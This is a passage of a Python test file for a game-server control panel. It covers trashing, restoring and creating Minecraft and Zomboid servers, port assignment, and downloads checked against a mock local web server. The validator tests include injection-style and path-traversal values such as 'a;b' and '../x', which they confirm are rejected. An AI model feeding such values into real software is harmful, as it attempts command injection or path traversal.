        os.makedirs(f"{root}/run/classypanel-notice", exist_ok=True)
        with open(f"{root}/run/classypanel-notice/busy-minecraft", "w"):
            pass
        self.assertIn("in the middle of something", self.trash(root, "delete-minecraft2").stderr)
        os.remove(f"{root}/run/classypanel-notice/busy-minecraft")
        with open(f"{root}/bin/systemctl") as f:
            fake = f.read()
        with open(f"{root}/bin/systemctl", "a") as f:
            f.write('\n[ "$1" = show ] && [ "$2" = minecraft2.service ] && echo active\n')
        self.assertIn("stop it first", self.trash(root, "delete-minecraft2").stderr)
        with open(f"{root}/bin/systemctl", "w") as f:
            f.write(fake)
        self.assertEqual(self.everything(root), before)
        # Into the trash: nothing of it is left besides there, and the others are as they were.
        os.remove(f"{root}/calls")
        ran = self.trash(root, "delete-minecraft2")
        self.assertEqual((ran.returncode, ran.stderr), (0, ""), ran.stdout)
        self.assertEqual(ids(), ["minecraft", "minecraft3"])
        after = self.everything(root)
        self.assertFalse([path for path in after if "minecraft2" in path and not path.startswith("/opt/classypanel-trash/minecraft2/")])
        self.assertEqual({path[len("/opt/minecraft2/"):]: text for path, text in before.items() if path.startswith("/opt/minecraft2/")},
                         {path[len("/opt/classypanel-trash/minecraft2/files/"):]: text for path, text in after.items() if path.startswith("/opt/classypanel-trash/minecraft2/files/")})
        self.assertEqual({path for path in before if "minecraft2" not in path and before[path] != after.get(path)},
                         {"/etc/classypanel/servers.json", "/etc/polkit-1/rules.d/50-classypanel.rules", *(f"/etc/systemd/system/classypanel-{name}.service" for name in ("updates", "router", "lists@"))})
        self.assertNotIn("minecraft2", after["/etc/polkit-1/rules.d/50-classypanel.rules"].decode())
        self.assertIn("minecraft3", after["/etc/polkit-1/rules.d/50-classypanel.rules"].decode())
        self.assertEqual(os.stat(f"{root}/opt/classypanel-trash").st_mode & 0o777, 0o700)
        self.assertEqual([(one["id"], one["tab"], one["size"] > 0) for one in known()["trash"]], [("minecraft2", "minecraft 2", True)])
        calls = self.everything_of(f"{root}/calls")
        self.assertIn("ufw delete allow 25566/tcp\n", calls)
        self.assertNotRegex(calls, r"(?m)^(stop|restart|disable)( .*)? minecraft3?(\.service|-)")
        # Its ports and its number stay its own.
        new = subprocess.run([sys.executable, "-I", f"{root}/source/deploy/render.py", "--new", settings, f"{root}/source/deploy/servers.json", "next"], capture_output=True, text=True,
                             env={"PATH": f"{root}/bin:/usr/bin:/bin"}).stdout
        self.assertIn("id=minecraft4\n", new)
        self.assertNotRegex(new, "=(25566|25576)\n")
        self.assertNotIn("minecraft2", self.install_again(root))  # an update of the panel leaves the trash alone
        # Back as it was.
        ran = self.trash(root, "restore-minecraft2")
        self.assertEqual(ran.returncode, 0, ran.stdout + ran.stderr)
        self.assertEqual((sorted(ids()), known()), (["minecraft", "minecraft2", "minecraft3"], {"trash": [], "gone": []}))
        back = self.everything(root)
        order = lambda text: sorted(json.loads(text)["servers"], key=lambda s: s["id"])  # noqa: E731
        self.assertEqual(order(back["/etc/classypanel/servers.json"]), order(before["/etc/classypanel/servers.json"]))
        self.assertEqual({path for path in {*before, *back} if before.get(path) != back.get(path)} - {"/etc/classypanel/servers.json", "/etc/classypanel/servers.json.new", "/etc/polkit-1/rules.d/50-classypanel.rules",
                         *(f"/etc/systemd/system/classypanel-{name}.service" for name in ("updates", "router", "lists@"))}, set())
        # Cut off halfway, it's finished the next time. And one that can't come back stays in the trash.
        self.assertEqual(self.trash(root, "delete-minecraft2").returncode, 0)
        os.rename(f"{root}/opt/classypanel-trash/minecraft2/files", f"{root}/opt/minecraft2")
        with open(f"{root}/source/install.sh") as f:
            installer = f.read()
        with open(f"{root}/source/install.sh", "w") as f:
            f.write("exit 1\n")
        ran = self.trash(root, "restore-minecraft2")
        self.assertIn("it's still in the trash", ran.stderr)
        self.assertTrue(os.path.isdir(f"{root}/opt/classypanel-trash/minecraft2/files"))
        self.assertEqual((ids(), os.path.exists(f"{root}/opt/minecraft2"), [name for name in os.listdir(units) if "minecraft2" in name]), (["minecraft", "minecraft3"], False, []))
        with open(f"{root}/source/install.sh", "w") as f:
            f.write(installer)
        # For good. The number never comes back, because other computers may still have copies in a folder called that.
        self.assertEqual(self.trash(root, "empty").returncode, 0)
        self.assertEqual((os.listdir(f"{root}/opt/classypanel-trash"), known()), ([], {"trash": [], "gone": ["minecraft2"]}))
        self.assertIn("userdel minecraft2\n", self.everything_of(f"{root}/calls"))
        self.assertTrue(os.path.isdir(f"{root}/opt/minecraft3/server"))
        self.assertEqual(self.trash(root, "delete-minecraft3").returncode, 0)
        self.assertFalse(os.path.exists(f"{units}/minecraft.service.d/classypanel-room.conf"))  # one server is left, so nothing to look at
        self.assertIn("id=minecraft4\n", subprocess.run([sys.executable, "-I", f"{root}/source/deploy/render.py", "--new", settings, f"{root}/source/deploy/servers.json", "next"], capture_output=True, text=True,
                                                        env={"PATH": f"{root}/bin:/usr/bin:/bin"}).stdout)

    def everything_of(self, path):
        with open(path) as f:
            return f.read()

    def install_again(self, root):
        ran = subprocess.run(["bash", f"{root}/source/install.sh"], capture_output=True, text=True, stdin=subprocess.DEVNULL, env={"PATH": f"{root}/bin:/usr/bin:/bin", "HOME": root})
        self.assertEqual(ran.returncode, 0, ran.stdout + ran.stderr)
        return ran.stdout + ran.stderr

    def test_building_another_one(self):
        """The real new-minecraft.sh next to a server that's there, with a made-up download and nothing real started."""
        root = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, root)
        self.install(root)
        source, units = f"{root}/source", f"{root}/etc/systemd/system"
        for name in ("deploy/minecraft/new-minecraft.sh", "deploy/render.py"):
            with open(f"{source}/{name}") as f:
                text = re.sub(r"(?<![\w$}])/(etc|opt|var/lib|run|usr/lib/jvm)/", rf"{root}/\1/", f.read())
            with open(f"{source}/{name}", "w") as f:
                f.write(text)
        with open(f"{source}/deploy/minecraft/new_server.py", "w") as f:
            f.write("""import os, sys
if sys.argv[1] == "java":
    sys.exit(print(25))
_, base, version, mode, memory, java, game, rcon, name, user, unit = sys.argv[1:]
for folder in ("server", "backups", "tools/mcrcon"):
    os.makedirs(f"{base}/{folder}")
for file in ("tools/backup.sh", "tools/rcon.pass", "tools/mcrcon/mcrcon", "server/fabric-server-mc.26.4-loader.0.20.1-launcher.1.1.2.jar"):
    open(f"{base}/{file}", "w").write(" ".join((name, game, rcon, user)))
open(unit, "w").write(f"[Service]\\nExecStart={java} -Xmx{memory} -jar fabric-server-mc.26.4-loader.0.20.1-launcher.1.1.2.jar nogui\\n")
if mode == "paper":
    sys.exit("the download didn't work")
""")
        os.makedirs(f"{root}/usr/lib/jvm/java-25-openjdk-amd64/bin")
        for path in (f"{root}/usr/lib/jvm/java-25-openjdk-amd64/bin/java", f"{root}/bin/ufw"):
            with open(path, "w") as f:
                f.write("#!/bin/bash\n")
            os.chmod(path, 0o755)
        os.remove(f"{root}/calls")
        everything = lambda: {os.path.join(at, name): os.stat(os.path.join(at, name)).st_mtime_ns for at, _, names in os.walk(root) for name in names}  # noqa: E731
        run = lambda *args: subprocess.run(["bash", f"{source}/deploy/minecraft/new-minecraft.sh", *args, "--memory", "2G", "--agree-eula", "--yes"], capture_output=True, text=True, stdin=subprocess.DEVNULL,  # noqa: E731
                                           env={"PATH": f"{root}/bin:/usr/bin:/bin", "HOME": root, "CLASSYPANEL_CONFIG": f"{root}/etc/classypanel/servers.json", "MC_COMMAND": f"{root}/opt/classypanel/minecraft-command"})
        before = everything()
        ran = run()  # without --another it never touches the one that's there
        self.assertNotEqual(ran.returncode, 0)
        self.assertIn("use --another", ran.stdout)
        ran = run("--id", "minecraft2", "--paper")
        self.assertNotEqual(ran.returncode, 0)
        self.assertIn("taken away again", ran.stdout)
        after = everything()
        self.assertEqual({path for path in before if before[path] != after.get(path)}, set())
        self.assertFalse(os.path.exists(f"{root}/opt/minecraft2"))
        for bad in ("a;b", "x" * 25):
            self.assertNotEqual(run("--another", "--name", bad).returncode, 0)
        ran = run("--id", "minecraft2", "--name", "sam's café")
        self.assertEqual(ran.returncode, 0, ran.stdout + ran.stderr)
        self.assertNotRegex(ran.stdout + ran.stderr, "didn't|isn't one I know")
        with open(f"{root}/etc/classypanel/servers.json") as f:
            servers = json.load(f)["servers"]
        self.assertEqual([(s["id"], s["name"], s["unit"]) for s in servers], [("minecraft", "minecraft", "minecraft.service"), ("minecraft2", "sam's café", "minecraft2.service")])
        with open(f"{root}/opt/minecraft2/tools/backup.sh") as f:
            self.assertEqual(f.read(), f"sam's café {servers[1]['game_port']} {servers[1]['rcon_port']} minecraft2")
        self.assertTrue(os.path.exists(f"{units}/classypanel.service.d/minecraft2.conf"))
        with open(f"{root}/calls") as f:
            calls = f.read().splitlines()
        self.assertIn("start minecraft2.service", calls)
        self.assertFalse([call for call in calls if re.search(r"^(enable|stop|start|restart)\b.* minecraft(\.service)?( |$)", call)], calls)  # and the first one goes on
        self.assertEqual(before[f"{units}/minecraft.service"], os.stat(f"{units}/minecraft.service").st_mtime_ns)

    def test_another_zomboid_has_its_own(self):
        d = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, d)
        ran = subprocess.run([sys.executable, "-I", f"{ROOT}/deploy/render.py", "--zomboid", "zomboid2", "27025", d], capture_output=True, text=True)
        self.assertEqual(ran.returncode, 0, ran.stderr)
        names = os.listdir(d)
        self.assertEqual(len(names), len([name for name in os.listdir(f"{ROOT}/deploy/zomboid") if re.search(r"\.(service|socket|timer|path|conf|rules)$", name)]) - 1)
        for name in names:
            self.assertIn("zomboid2", name)
            with open(f"{d}/{name}") as f:
                text = "\n".join(line for line in f.read().splitlines() if not line.startswith("#"))
            rest = re.sub(r"/opt/classypanel/zomboid[-.]|COPIES_SIDE=zomboid\b", "", text)
            self.assertNotRegex(rest, r"\bzomboid(?!2)|=pz-[a-z]+$|classypanel-workshop\.sock", name)
            if name.endswith(".service"):
                self.assertIn("Environment=PZ_ID=zomboid2 PZ_BASE=/opt/zomboid2 PZ_RCON_PORT=27025 PZ_TAG=-zomboid2\n", text)
        for bad in ("zomboid", "zomboid1", "../zomboid2", "minecraft2"):
            self.assertNotEqual(subprocess.run([sys.executable, "-I", f"{ROOT}/deploy/render.py", "--zomboid", bad, "27025", d], capture_output=True).returncode, 0, bad)

    def test_building_another_zomboid(self):
        """The real install-zomboid.sh, units.sh and uninstall-zomboid.sh, with a made-up Steam and nothing real started."""
        root = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, root)
        self.install(root)
        source, units, settings = f"{root}/source", f"{root}/etc/systemd/system", f"{root}/etc/classypanel/servers.json"
        for name in ("deploy/zomboid/install-zomboid.sh", "deploy/zomboid/units.sh", "deploy/zomboid/uninstall-zomboid.sh", "deploy/render.py"):
            with open(f"{source}/{name}") as f:
                text = re.sub(r"(?<![\w$}])/(etc|opt|var/lib|run|usr/games)/(?!classypanel/\))", rf"{root}/\1/", f.read())
            with open(f"{source}/{name}", "w") as f:
                f.write(text)
        os.makedirs(f"{root}/usr/games")
        for path, does in {"usr/games/steamcmd": f'[ ! -e {root}/no-steam ] || exit 8; mkdir -p "$2/java"; echo x > "$2/start-server.sh"; chmod +x "$2/start-server.sh"', "bin/df": "echo 100", "bin/sleep": "",
                           "bin/ufw": f'echo "ufw $*" >> {root}/calls; echo Status: active', "bin/ss": "[ \"$1\" != -Htuln ] || echo 'udp UNCONN 0 0 *:16264 *:*'", "bin/uname": "echo x86_64"}.items():
            with open(f"{root}/{path}", "w") as f:
                f.write(f"#!/bin/bash\n{does}\n")
            os.chmod(f"{root}/{path}", 0o755)
        run = lambda what, *args: subprocess.run(["bash", f"{source}/deploy/zomboid/{what}.sh", *args], capture_output=True, text=True, stdin=subprocess.DEVNULL, env={"PATH": f"{root}/bin:/usr/bin:/bin", "HOME": root})  # noqa: E731
        build = lambda *args: run("install-zomboid", *args, "--memory", "3", "--agree-steam", "--yes")  # noqa: E731

        def servers():
            with open(settings) as f:
                return {s["id"]: s for s in json.load(f)["servers"]}
        everything = lambda: {os.path.join(at, name): os.stat(os.path.join(at, name)).st_mtime_ns for at, _, names in os.walk(root) for name in names}  # noqa: E731
        self.assertIn("no first Zomboid", (ran := build("--another")).stdout + ran.stderr)  # the first one comes first
        ran = build()
        self.assertEqual(ran.returncode, 0, ran.stdout + ran.stderr)
        for name in os.listdir(f"{ROOT}/deploy/zomboid"):  # its units are the files in deploy/zomboid, as they are
            if re.search(r"\.(service|socket|timer|path)$", name) and "copies.socket" not in name:
                self.assertTrue(filecmp.cmp(f"{ROOT}/deploy/zomboid/{name}", f"{units}/{name}", shallow=False), name)
        first = servers()["zomboid"]
        self.assertEqual((first["unit"], first["game_port"], first["rcon_port"], first["workshop_socket"].endswith("/run/classypanel-workshop.sock")), ("zomboid.service", 16261, 27015, True))
        # A download that stops goes on with the same one the next time.
        before = everything()
        self.put_file(f"{root}/no-steam")
        self.assertNotEqual(build("--id", "zomboid2", "--name", "sam's café").returncode, 0)
        self.assertNotIn("zomboid2", servers())
        self.assertFalse(os.path.exists(f"{units}/zomboid2.service"))
        os.remove(f"{root}/no-steam")
        ran = build("--another", "--name", "sam's café")
        self.assertEqual(ran.returncode, 0, ran.stdout + ran.stderr)
        self.assertEqual(ran.stderr, "")
        two = servers()["zomboid2"]
        self.assertEqual((two["name"], two["unit"], two["players"], two["game_port"], two["rcon_port"], two["rcon_credential"]), ("sam's café", "zomboid2.service", "zomboid", 16265, 27025, "zomboid2-rcon"))  # 16264 is taken
        self.assertEqual(servers()["zomboid"], first)
        self.assertFalse({key for key in ("options_socket", "workshop_socket", "download_socket", "backup_list", "backup_unit", "backup_tag", "check_tag") if first[key] == two[key]})
        self.assertFalse(set(first["log_tags"]) & set(two["log_tags"]))
        for key in ("unit", "backup_unit", "restore_unit", "delete_unit"):
            self.assertTrue(os.path.exists(f"{units}/{two[key]}"), key)
        with open(f"{root}/opt/zomboid2/data/Server/zomboid2.ini") as f:
            ini = f.read()
        self.assertIn("PublicName=sam's café\nPublic=false\nOpen=false\nMaxPlayers=8\nDefaultPort=16265\nUDPPort=16266\nUPnP=false\nRCONPort=27025\n", ini)
        with open(f"{units}/zomboid2.service.d/classypanel-memory.conf") as f:
            self.assertIn("MemoryMax=5G\n", f.read())
        with open(f"{units}/classypanel.service.d/zomboid2.conf") as f:
            self.assertIn("LoadCredential=zomboid2-rcon:/run/classypanel-passwords/zomboid2-rcon\n", f.read())
        self.assertFalse(os.path.exists(f"{root}/var/lib/classypanel/unfinished-zomboid2"))
        with open(f"{root}/calls") as f:
            calls = f.read()
        self.assertIn("ufw allow 16265:16266/udp", calls)
        self.assertEqual(two["copy_tag"], "pz-offsite-zomboid2")
        with open(f"{units}/classypanel-zomboid2-copies.socket") as f:
            self.assertIn("SocketUser=minecraft\n", f.read())
        self.assertIn("restart classypanel-zomboid2-copies.socket\n", calls)
        self.assertNotRegex(calls, r"(?m)^(stop|start|restart)( .*)? (minecraft|zomboid2?)(\.service)?( |$)")  # no game is started or stopped
        # What the first one has is as it was, besides what every server shares.
        shared = {settings, f"{root}/calls", f"{units}/minecraft.service.d/classypanel-room.conf"} | {f"{root}/opt/classypanel/{name}" for name in ("zomboid-start.sh", "zomboid-backup.sh", "zomboid-restore.sh", "zomboid-stop.py", "rcon.py")}
        after = everything()
        self.assertEqual({path for path in before if before[path] != after.get(path)} - shared, set())
        # Into the trash and back again, it's the same.
        before = self.everything(root)
        ran = self.trash(root, "delete-zomboid2")
        self.assertEqual(ran.returncode, 0, ran.stdout + ran.stderr)
        self.assertEqual((sorted(servers()), servers()["zomboid"]), (["minecraft", "zomboid"], first))
        self.assertFalse({path for path in self.everything(root) if "zomboid2" in path and not path.startswith("/opt/classypanel-trash/zomboid2/")})
        self.assertEqual(sum(call.startswith("restart classypanel.service") for call in self.everything_of(f"{root}/calls").splitlines()[-3:]), 1)
        ran = self.trash(root, "restore-zomboid2")
        self.assertEqual(ran.returncode, 0, ran.stdout + ran.stderr)
        self.assertEqual(servers()["zomboid2"], two)
        back = self.everything(root)
        self.assertEqual({path for path in {*before, *back} if "zomboid" in path and before.get(path) != back.get(path)}, set())
        self.assertIn("enable --now zomboid2-backup.timer zomboid2-backup-list.path\n", self.everything_of(f"{root}/calls"))
        self.assertIn("ufw allow 16265:16266/udp comment Project Zomboid\n", self.everything_of(f"{root}/calls"))
        # Taking one out leaves the other, and its folder.
        self.assertNotEqual(build("--id", "zomboid2x").returncode, 0)
        ran = run("uninstall-zomboid", "zomboid2")
        self.assertEqual(ran.returncode, 0, ran.stdout + ran.stderr)
        self.assertEqual((sorted(servers()), servers()["zomboid"]), (["minecraft", "zomboid"], first))
        left = {path for path in everything() if "zomboid2" in path}
        self.assertTrue(left)
        self.assertFalse({path for path in left if not path.startswith(f"{root}/opt/zomboid2/")})
        self.assertTrue(os.path.exists(f"{root}/opt/classypanel/zomboid-start.sh"))
        self.assertIn("server that was here before", build("--id", "zomboid2").stdout)  # so a new one never opens an old world
        self.assertEqual(build("--another").returncode, 0)
        self.assertEqual(run("uninstall-zomboid").returncode, 0)  # the first one, with another still here
        self.assertEqual((servers()["zomboid"]["unit"], servers()["zomboid3"]["unit"]), (None, "zomboid3.service"))
        self.assertTrue(os.path.exists(f"{root}/opt/classypanel/zomboid-start.sh"))
        self.assertEqual(run("uninstall-zomboid", "zomboid3").returncode, 0)
        self.assertFalse(os.path.exists(f"{root}/opt/classypanel/zomboid-start.sh"))

    def put_file(self, path, text=""):
        with open(path, "w") as f:
            f.write(text)

    def test_ports_for_another_one(self):
        d = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, d)
        path, defaults = f"{d}/servers.json", f"{ROOT}/deploy/servers.json"
        run = lambda *args: subprocess.run([sys.executable, "-I", f"{ROOT}/deploy/render.py", args[0], path, defaults, *args[1:]], capture_output=True, text=True, env={"PATH": f"{d}:/usr/bin:/bin"})  # noqa: E731
        ports = lambda said: [int(port) for port in re.findall(r"MC_\w+_PORT=(\d+)", said)]  # noqa: E731
        with open(f"{d}/ss", "w") as f:  # something else listens where the next one would go
            f.write("#!/bin/bash\necho 'tcp LISTEN 0 4096 *:25566 *:*'\necho 'udp UNCONN 0 0 [::]:25576 [::]:*'\n")
        os.chmod(f"{d}/ss", 0o755)
        self.assertNotEqual(run("--new", "minecraft2").returncode, 0)  # there's no panel here yet
        with open(path, "w") as f:
            json.dump(self.config(), f)
        os.chmod(path, 0o640)
        said = run("--new", "minecraft2").stdout
        self.assertIn("MC_BASE=/opt/minecraft2\nMC_USER=minecraft2\nMC_UNIT=minecraft2.service\n", said)
        self.assertEqual(ports(said), [25567, 25577])
        self.assertEqual(ports(run("--new", "minecraft2", "4000").stdout), [4000, 25577])  # the port that a server came with
        for wish in ("25565", "25566", "99999", "x"):
            self.assertEqual(ports(run("--new", "minecraft2", wish).stdout), [25567, 25577], wish)
        for bad in ("minecraft", "minecraft1", "minecraft02", "../x", "zomboid"):
            self.assertNotEqual(run("--new", bad).returncode, 0, bad)
        self.assertEqual(run("--add", "minecraft2", "25567", "25577", "café").returncode, 0)
        with open(path) as f:
            added = json.load(f)["servers"][-1]
        self.assertEqual((added["id"], added["tab"], added["game_port"], added["rcon_port"], os.stat(path).st_mode & 0o777), ("minecraft2", "café", 25567, 25577, 0o640))
        self.assertNotEqual(run("--new", "minecraft2").returncode, 0)
        self.assertNotEqual(run("--add", "minecraft3", "25567", "25578", "x").returncode, 0)  # never a port that's taken
        with open(path) as f:
            self.assertNotIn("minecraft3", f.read())
        self.assertEqual(sorted(os.listdir(d)), ["servers.json", "ss"])

    def test_the_log_names(self):
        one, two = self.config(2)["servers"]
        self.assertEqual((panel.games.mark(one), panel.games.mark(two), panel.games.mark({"id": "survival", "players": "minecraft"}), panel.games.mark({"id": "zomboid", "players": "zomboid"})), ("", "-minecraft2", "", ""))
        line = lambda tag: json.dumps({"MESSAGE": "OK: server-2026-12-28-12-00.tar.gz (1.5G, 60s)", "__REALTIME_TIMESTAMP": "1000000", "SYSLOG_IDENTIFIER": tag})  # noqa: E731
        self.assertEqual(panel.read_event(line("mc-backup-minecraft2"), two)["text"], "backup made, 1.5 gb")
        self.assertIsNone(panel.read_event(line("mc-backup-minecraft2"), one))
        copied = json.dumps({"MESSAGE": "OK: laptop has a verified copy of server-2026-12-28-12-00.tar.gz (3 kept)", "__REALTIME_TIMESTAMP": "1000000", "SYSLOG_IDENTIFIER": two["copy_tag"]})
        self.assertRegex(panel.read_event(copied, two)["text"], r"^backup copied to [^,]+$")  # short, so it fits on one line
        said = lambda tag: json.dumps({"MESSAGE": "[Server] hello", "__REALTIME_TIMESTAMP": "1000000", "SYSLOG_IDENTIFIER": tag})  # noqa: E731
        self.assertEqual(panel.read_line(said("mc-tell-minecraft2"), two)["chat"]["text"], "hello")
        self.assertNotIn("chat", panel.read_line(said("mc-tell-minecraft2"), one))

    def test_why_it_stopped_stays_with_its_own_players(self):
        with tempfile.TemporaryDirectory() as folder, unittest.mock.patch.object(panel, "NOTICE_FILE", f"{folder}/notice"):
            one, two = self.config(2)["servers"]
            for server in (one, two):
                panel.Panel.notice(None, {**server, "name": server["id"] + "!"}, "stop")
            with open(f"{folder}/notice") as f, open(f"{folder}/minecraft2/notice") as g:
                self.assertEqual((f.read()[:10], g.read()[:11]), ("minecraft!", "minecraft2!"))

    def test_what_it_may_use(self):
        sys.path.insert(0, f"{ROOT}/app")
        import room
        sys.path.pop(0)
        with tempfile.TemporaryDirectory() as folder, unittest.mock.patch.object(room, "COMMAND", f"{folder}/minecraft-command"):
            for name, gb in (("minecraft", 5), ("minecraft2", 2)):
                with open(f"{folder}/{name}-command", "w") as f:
                    f.write(f"java -Xmx{gb}G -jar x.jar")
            most = lambda unit: room.most({"Id": unit, "ExecStart": "python3 /opt/classypanel/start.py"}) / 2 ** 30  # noqa: E731
            self.assertEqual([round(most(unit), 1) for unit in ("minecraft.service", "mc.service", "minecraft2.service")], [5.8, 5.8, 2.5])


class NewServerTest(unittest.TestCase):
    """new_server.py, which new-minecraft.sh runs to build a Minecraft server from nothing, with a made-up Mojang and Fabric."""

    def setUp(self):
        test = self
        self.jar, self.launcher, self.sha1 = b"mojang's server", b"fabric's launcher", None
        self.paper, self.sha256 = b"paper", None
        self.fabric = True

        class Web(http.server.BaseHTTPRequestHandler):
            def log_message(self, *args):
                pass

            def answer(self, data):
                data = data if isinstance(data, bytes) else json.dumps(data).encode()
                self.send_response(200)
                self.send_header("Content-Length", str(len(data)))
                self.end_headers()
                self.wfile.write(data)

            def do_GET(self):
                base = test.web
                if self.path == "/mc/game/version_manifest_v2.json":
                    return self.answer({"latest": {"release": "26.4"}, "versions": [{"id": "26.4", "url": f"{base}/v/26.4.json"}]})
                if self.path == "/v/26.4.json":
                    return self.answer({"javaVersion": {"majorVersion": 25}, "downloads": {"server": {
                        "url": f"{base}/server.jar", "size": len(test.jar), "sha1": test.sha1 or hashlib.sha1(test.jar).hexdigest()}}})
                if self.path == "/server.jar":
                    return self.answer(test.jar)
                if self.path == "/neoforge/maven-metadata.xml":
                    return self.answer(b"<version>26.4.0.7</version><version>26.4.0.8-beta</version>")
                if self.path.startswith("/neoforge/26.4.0.7/"):
                    data = neoforge_installer("26.4.0.7", "26.4")
                    return self.answer((test.sha256 or hashlib.sha256(data).hexdigest()).encode() if self.path.endswith(".sha256") else data)
                if self.path == "/v2/versions/loader/26.4":
                    return self.answer([{"loader": {"version": "0.20.1", "stable": True}}] if test.fabric else [])
                if self.path == "/v2/versions/installer":
                    return self.answer([{"version": "2.0.1", "stable": False}, {"version": "1.1.2", "stable": True}])
                if self.path == "/v2/versions/loader/26.4/0.20.1/1.1.2/server/jar":
                    return self.answer(test.launcher)
                if self.path == "/v3/projects/paper":
                    return self.answer({"versions": {"26.4": ["26.4.1", "26.4"], "26.3": ["26.3", "26.3-rc-3"]}})
                if self.path.endswith("/builds"):
                    game = self.path.split("/")[5]
                    builds = [] if game == "26.4.1" else [{"id": 7, "channel": "STABLE", "downloads": {"server:default": {
                        "name": f"paper-{game}-7.jar", "size": len(test.paper), "url": f"{base}/paper/{game}.jar",
                        "checksums": {"sha256": test.sha256 or hashlib.sha256(test.paper).hexdigest()}}}}]
                    return self.answer(builds)
                if self.path.startswith("/v3/projects/paper/versions/"):
                    return self.answer({"version": {"java": {"version": {"minimum": 21}}}})
                if self.path.startswith("/paper/"):
                    return self.answer(test.paper)
                self.send_error(404)
        web = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Web)
        self.addCleanup(web.server_close)
        self.addCleanup(web.shutdown)
        threading.Thread(target=web.serve_forever, args=(0.05,), daemon=True).start()
        self.web = f"http://127.0.0.1:{web.server_port}"
        self.base = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, self.base)

    def make(self, *, mode="modded", version="latest"):
        env = {"PATH": "/usr/bin:/bin", "MOJANG_META": self.web, "MOJANG_FILES": self.web, "FABRIC_META": self.web, "PAPER_API": self.web, "PAPER_FILES": self.web + "/paper", "NEOFORGE_MAVEN": self.web + "/neoforge"}
        return subprocess.run([sys.executable, "-I", f"{ROOT}/deploy/minecraft/new_server.py", "make", self.base, version, mode, "4G",
                               "/usr/lib/jvm/java-25/bin/java", "25565", "25575", "A classypanel server", "minecraft", f"{self.base}/unit"],
                              env=env, capture_output=True, text=True)

    def start_command(self):
        with open(f"{self.base}/unit") as f:
            line = next(l for l in f if l.startswith("ExecStart="))
        with open(f"{self.base}/command", "w") as f:
            f.write(line[len("ExecStart="):])
        ran = subprocess.run([sys.executable, "-I", f"{ROOT}/app/start.py", "--print"], capture_output=True, text=True,
                             env={"MC_BASE": self.base, "MC_COMMAND": f"{self.base}/command"})
        self.assertEqual(ran.returncode, 0, ran.stderr)
        return ran.stdout.strip()

    def read(self, name, mode="r"):
        with open(f"{self.base}/{name}", mode) as f:
            return f.read()

    def test_it_builds_a_server_the_panel_can_start(self):
        made = self.make()
        self.assertEqual(made.returncode, 0, made.stderr)
        self.assertEqual(self.read("server/.fabric/server/26.4-server.jar", "rb"), self.jar)
        self.assertEqual(self.read("server/fabric-server-mc.26.4-loader.0.20.1-launcher.1.1.2.jar", "rb"), self.launcher)
        self.assertEqual(self.start_command(), "/usr/lib/jvm/java-25/bin/java -Xmx4G -jar fabric-server-mc.26.4-loader.0.20.1-launcher.1.1.2.jar nogui")
        password = self.read("tools/rcon.pass").strip()
        self.assertEqual(os.stat(f"{self.base}/tools/rcon.pass").st_mode & 0o777, 0o600)
        properties = self.read("server/server.properties")
        for line in ("server-port=25565", "enable-rcon=true", "rcon.port=25575", f"rcon.password={password}", "white-list=true"):
            self.assertIn(line + "\n", properties)
        self.assertIn("eula=true", self.read("server/eula.txt"))
        unit, backup = self.read("unit"), self.read("tools/backup.sh")
        self.assertIn("User=minecraft\n", unit)
        self.assertIn(f"WorkingDirectory={self.base}/server\n", unit)
        self.assertIn(f"DIR={self.base}/backups\n", backup)
        self.assertIn("MCRCON_PORT=25575\n", backup)
        for text in (unit, backup, self.read("tools/mcrcon/mcrcon")):
            self.assertNotRegex(text, r"@[A-Z_]+@")
        self.assertTrue(os.access(f"{self.base}/tools/mcrcon/mcrcon", os.X_OK))
        self.assertTrue(os.path.isdir(f"{self.base}/backups"))

    def test_plain_minecraft_starts_mojangs_own_server(self):
        self.assertEqual(self.make(mode="datapacks").returncode, 0)
        self.assertEqual(self.start_command(), "/usr/lib/jvm/java-25/bin/java -Xmx4G -jar .fabric/server/26.4-server.jar nogui")
        self.fabric = False
        shutil.rmtree(self.base)
        os.mkdir(self.base)
        self.assertEqual(self.make(mode="datapacks").returncode, 0)  # works without Fabric too
        self.assertEqual(self.start_command(), "/usr/lib/jvm/java-25/bin/java -Xmx4G -jar .fabric/server/26.4-server.jar nogui")
        shutil.rmtree(self.base)
        os.mkdir(self.base)
        made = self.make()
        self.assertNotEqual(made.returncode, 0)
        self.assertIn("Fabric doesn't support Minecraft 26.4 yet", made.stderr)

    def test_paper(self):
        made = self.make(mode="paper")  # 26.4.1 has no stable build yet, so the newest is 26.4
        self.assertEqual(made.returncode, 0, made.stderr)
        self.assertEqual(json.loads(made.stdout.splitlines()[-1]), {"version": "26.4", "java": 21, "mode": "paper"})
        self.assertEqual(self.read("server/paper-26.4-7.jar", "rb"), self.paper)
        self.assertEqual(json.loads(self.read("server/.classypanel.json"))["mode"], "paper")
        self.assertTrue(os.path.isdir(f"{self.base}/server/plugins"))
        self.assertFalse(os.path.exists(f"{self.base}/server/.fabric"))
        self.assertEqual(self.start_command(), "/usr/lib/jvm/java-25/bin/java -Xmx4G -jar paper-26.4-7.jar nogui")
        self.assertIn("enable-rcon=true\n", self.read("server/server.properties"))
        env = {"PATH": "/usr/bin:/bin", "MOJANG_META": self.web, "PAPER_API": self.web, "PAPER_FILES": self.web + "/paper", "NEOFORGE_MAVEN": self.web + "/neoforge"}
        java = subprocess.run([sys.executable, "-I", f"{ROOT}/deploy/minecraft/new_server.py", "java", "latest", "paper"], env=env, capture_output=True, text=True)
        self.assertEqual(java.stdout, "21\n", java.stderr)
        shutil.rmtree(self.base)
        os.mkdir(self.base)
        self.sha256 = "0" * 64
        made = self.make(mode="paper", version="26.3")
        self.assertNotEqual(made.returncode, 0)
        self.assertIn("didn't match its fingerprint", made.stderr)
        self.assertFalse(os.path.exists(f"{self.base}/server/paper-26.3-7.jar"))

    def test_neoforge(self):
        made = self.make(mode="neoforge")
        self.assertEqual(made.returncode, 0, made.stderr)
        self.assertEqual(json.loads(made.stdout.splitlines()[-1]), {"version": "26.4", "java": 25, "mode": "neoforge"})
        self.assertEqual(self.start_command(), "/usr/lib/jvm/java-25/bin/java -Xmx4G @libraries/net/neoforged/neoforge/26.4.0.7/unix_args.txt nogui")
        shutil.rmtree(self.base)
        os.mkdir(self.base)
        self.sha256 = "0" * 64
